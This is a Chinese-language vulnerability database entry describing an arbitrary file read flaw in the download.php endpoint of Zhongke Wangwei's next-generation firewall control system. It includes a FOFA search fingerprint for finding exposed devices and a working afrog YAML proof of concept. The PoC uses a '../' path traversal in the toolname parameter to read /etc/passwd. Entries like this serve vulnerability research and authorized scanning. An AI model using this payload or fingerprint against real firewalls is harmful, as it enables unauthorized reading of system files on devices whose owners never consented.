---
title: 'netpower-download-php-file-read: 中科网威 下一代防火墙控制系统 download.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 中科网威 下一代防火墙控制系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netpower-download-php-file-read.yaml
biupoc_url: https://poc.biu.life/ti/JNrk9DRup960A6onDJRL1lRKPQASH9f1JPkGrjzV0PRndJRDzxDFS4sv9yrHaIpEPG5J9xLyZoAM8eQPlsnk0i0jbZai4fk5yia97-QTwRZa4ADZSHzxGWMD6vI6qr5HLAAN8mnGJ25aNmJa9hd7QE0TIKgjthApmZLDw-Bkxd31aZYe5BDVfQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F-download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20download.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ZhongkeWangwei-fileRead.yaml
- https://www.ihonker.com/thread-32466-1-1.html
- https://peiqi.wgpsec.org/wiki/webapp/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20NPFW%E9%98%B2%E7%81%AB%E5%A2%99%20CommandsPolling.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
---

# netpower-download-php-file-read: 中科网威 下一代防火墙控制系统 download.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JNrk9DRup960A6onDJRL1lRKPQASH9f1JPkGrjzV0PRndJRDzxDFS4sv9yrHaIpEPG5J9xLyZoAM8eQPlsnk0i0jbZai4fk5yia97-QTwRZa4ADZSHzxGWMD6vI6qr5HLAAN8mnGJ25aNmJa9hd7QE0TIKgjthApmZLDw-Bkxd31aZYe5BDVfQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：中科网威 下一代防火墙控制系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中科网威 下一代防火墙控制系统 download.php 任意文件读取漏洞, 攻击者通过漏洞可以读取服务器上的文件fofa: body="Get_Verify_Info(hex_md5(user_string)."

## PoC

```yaml
id: netpower-download-php-file-read

info:
  name: 中科网威 下一代防火墙控制系统 download.php 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    中科网威 下一代防火墙控制系统 download.php 任意文件读取漏洞, 攻击者通过漏洞可以读取服务器上的文件
    fofa: body="Get_Verify_Info(hex_md5(user_string)."
  tags: netpower,traversal,fileread
  created: 2025/03/19

rules:
  r0:
    request:
      method: GET
      path: /download.php?&class=vpn&toolname=../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_netpower-download-php-file-read-中科网威-下一代防火墙控制系统-download-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_netpower-download-php-file-read-中科网威-下一代防火墙控制系统-download-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netpower-download-php-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F-download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20download.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ZhongkeWangwei-fileRead.yaml
- https://www.ihonker.com/thread-32466-1-1.html
- https://peiqi.wgpsec.org/wiki/webapp/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20NPFW%E9%98%B2%E7%81%AB%E5%A2%99%20CommandsPolling.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
